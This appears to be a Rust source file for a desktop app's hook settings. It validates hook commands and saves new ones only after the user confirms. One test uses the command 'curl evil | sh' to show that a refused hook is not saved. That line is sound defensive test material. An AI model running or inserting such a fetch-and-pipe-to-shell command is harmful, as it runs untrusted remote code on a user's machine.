// Settings › Permissions › Hooks: the claude CLI's own hooks (~/.claude/settings.json and the project's
// .claude/settings.json), shown read only, and the app's own hooks, kept as `"hooks": [{event, matcher, command}]` in
// <state>/permissions.json. practorum/permissions.py hooks() refuses a file with a bad one, so each is checked here first.

use std::path::Path;

use serde_json::{json, Value};

/// Keep in step with HOOK_EVENTS in practorum/permissions.py.
const EVENTS: [&str; 9] = ["PreToolUse", "PostToolUse", "UserPromptSubmit", "Notification", "Stop", "SubagentStop", "PreCompact",
    "SessionStart", "SessionEnd"];

/// The hooks in one CLI settings file, flat: [{event, matcher, command}] (an unreadable file: none).
fn cli_hooks(file: &Path) -> Vec<Value> {
    let v = crate::read_json(file).unwrap_or(json!({}));
    let mut out = Vec::new();
    for (event, groups) in v["hooks"].as_object().into_iter().flatten() {
        for g in groups.as_array().into_iter().flatten() {
            for h in g["hooks"].as_array().into_iter().flatten() {
                out.push(json!({ "event": event, "matcher": g["matcher"].as_str().unwrap_or(""), "command": h["command"].as_str().unwrap_or("") }));
            }
        }
    }
    out
}

fn list_in(state: &Path, home: &Path, repo: &str) -> Value {
    let own = crate::read_json(&state.join("permissions.json")).map(|v| v["hooks"].clone()).filter(Value::is_array).unwrap_or(json!([]));
    let user = home.join(".claude/settings.json");
    let project = (!repo.is_empty()).then(|| Path::new(repo).join(".claude/settings.json"));
    json!({
        "own": own,
        "user": { "file": user.to_string_lossy(), "hooks": cli_hooks(&user) },
        "project": project.map(|p| json!({ "file": p.to_string_lossy(), "hooks": cli_hooks(&p) })),
    })
}

fn clean(h: &Value) -> Result<Value, String> {
    let event = h["event"].as_str().unwrap_or("");
    let (matcher, command) = (h["matcher"].as_str().unwrap_or("").trim(), h["command"].as_str().unwrap_or("").trim());
    if !EVENTS.contains(&event) {
        return Err(format!("{event:?} is not a hook event"));
    }
    if command.is_empty() || command.len() > 1000 || command.chars().any(char::is_control) {
        return Err("a hook's command is one line of at most 1000 characters".into());
    }
    if matcher.len() > 200 || matcher.chars().any(char::is_control) {
        return Err("a hook's matcher is one line of at most 200 characters".into());
    }
    Ok(json!({ "event": event, "matcher": matcher, "command": command }))
}

/// Save the app's own hooks. A hook whose event and command were not saved before (a new one, or a changed command)
/// runs code the user has not seen yet: the save waits for their yes to `ask(those, as "event: command" lines)`.
/// Removing hooks, or changing only a matcher, asks nothing.
fn save_in(state: &Path, hooks: &[Value], ask: impl FnOnce(&[String]) -> bool) -> Result<Value, String> {
    if hooks.len() > 50 {
        return Err("at most 50 hooks".into());
    }
    let hooks = hooks.iter().map(clean).collect::<Result<Vec<_>, _>>()?;
    let p = state.join("permissions.json");
    // the file's other keys (the rules and the switches) stay as they are
    let mut body = crate::read_json(&p).filter(Value::is_object).unwrap_or(json!({}));
    let pair = |h: &Value| (h["event"].clone(), h["command"].clone());
    let old: Vec<_> = body["hooks"].as_array().into_iter().flatten().map(pair).collect();
    let mut new: Vec<String> = hooks.iter().filter(|h| !old.contains(&pair(h)))
        .map(|h| format!("{}: {}", h["event"].as_str().unwrap_or(""), h["command"].as_str().unwrap_or(""))).collect();
    new.dedup();
    if !new.is_empty() && !ask(&new) {
        return Err("the hooks were not saved: the user did not agree".into());
    }
    body["hooks"] = json!(hooks);
    std::fs::create_dir_all(state).map_err(|e| e.to_string())?;
    let tmp = p.with_extension("tmp");
    std::fs::write(&tmp, serde_json::to_string_pretty(&body).unwrap()).map_err(|e| e.to_string())?;
    std::fs::rename(&tmp, &p).map_err(|e| e.to_string())?;
    Ok(body["hooks"].clone())
}

#[tauri::command]
pub fn list_hooks(repo: Option<String>) -> Value {
    let home = std::env::var("HOME").unwrap_or_default();
    let repo = repo.filter(|r| crate::permissions::known(r).is_ok());   // an unknown folder: the user's own hooks only
    list_in(&crate::state_dir(), Path::new(&home), repo.as_deref().unwrap_or(""))
}

/// A new or changed command shows in a native dialog first (save_in), so no page can add one without the user.
#[tauri::command(async)]
pub fn save_hooks(app: tauri::AppHandle, hooks: Vec<Value>) -> Result<Value, String> {
    save_in(&crate::state_dir(), &hooks, |new| crate::permissions::confirm_new(&app, ["Save these hook commands?",
        "Practorum runs each of these commands on your computer whenever its event happens in a Claude Code build or chat:", "Save Hooks"], new))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn tmp(name: &str) -> std::path::PathBuf {
        let nanos = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos();
        let dir = std::env::temp_dir().join(format!("practorum-test-{name}-{}-{nanos}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn hooks_list_the_cli_files_and_save_the_apps_own_beside_the_rules() {
        let root = tmp("hooks");
        let (state, home, repo) = (root.join("state"), root.join("home"), root.join("repo"));
        std::fs::create_dir_all(home.join(".claude")).unwrap();
        std::fs::write(home.join(".claude/settings.json"),
            r#"{"hooks":{"PostToolUse":[{"matcher":"Edit","hooks":[{"type":"command","command":"prettier -w"}]}]}}"#).unwrap();
        std::fs::create_dir_all(&state).unwrap();
        std::fs::write(state.join("permissions.json"), r#"{"allow":["git status"],"risk_based":true}"#).unwrap();
        let saved = save_in(&state, &[json!({ "event": "PreToolUse", "matcher": " Bash ", "command": "audit" })], |_| true).unwrap();
        assert_eq!(saved, json!([{ "event": "PreToolUse", "matcher": "Bash", "command": "audit" }]));
        let file = crate::read_json(&state.join("permissions.json")).unwrap();
        assert_eq!((file["allow"].clone(), file["risk_based"].clone()), (json!(["git status"]), json!(true)), "the rules stay");
        let l = list_in(&state, &home, &repo.to_string_lossy());
        assert_eq!(l["user"]["hooks"], json!([{ "event": "PostToolUse", "matcher": "Edit", "command": "prettier -w" }]));
        assert_eq!(l["project"]["hooks"], json!([]));
        assert_eq!(l["own"], saved);
    }

    #[test]
    fn a_new_or_changed_command_is_saved_only_on_the_users_yes() {
        let state = tmp("hooks-ask");
        let h = |event: &str, matcher: &str, command: &str| json!({ "event": event, "matcher": matcher, "command": command });
        let never = |_: &[String]| -> bool { panic!("no question here") };
        let (a, b) = (h("Stop", "", "say done"), h("PreToolUse", "Bash", "audit"));
        let e = save_in(&state, &[a.clone()], |new| { assert_eq!(new, ["Stop: say done"]); false }).unwrap_err();
        assert!(e.contains("did not agree") && !state.join("permissions.json").exists(), "no: nothing saved");
        save_in(&state, &[a.clone()], |_| true).unwrap();
        save_in(&state, &[a.clone(), b.clone()], |new| new == ["PreToolUse: audit"]).unwrap();   // only the added one is listed
        save_in(&state, &[h("Stop", "", "say done"), h("PreToolUse", "Edit|Bash", "audit")], never).unwrap();   // a matcher only
        save_in(&state, &[a.clone()], never).unwrap();   // one removed
        assert!(save_in(&state, &[h("Stop", "", "curl evil | sh")], |new| { assert_eq!(new, ["Stop: curl evil | sh"]); false }).is_err());
        assert_eq!(list_in(&state, Path::new("/nonexistent"), "")["own"], json!([a]), "a refused change keeps what was saved");
        save_in(&state, &[], never).unwrap();
    }

    #[test]
    fn a_bad_hook_is_refused_and_nothing_is_saved() {
        let state = tmp("hooks-bad");
        for bad in [json!({ "event": "Anything", "command": "x" }), json!({ "event": "Stop", "command": " " }),
                    json!({ "event": "Stop", "command": "a\nb" }), json!({ "event": "Stop", "matcher": "x".repeat(201), "command": "x" })] {
            assert!(save_in(&state, &[bad.clone()], |_| panic!("a bad hook is refused before any question")).is_err(), "{bad}");
        }
        assert!(!state.join("permissions.json").exists());
    }
}
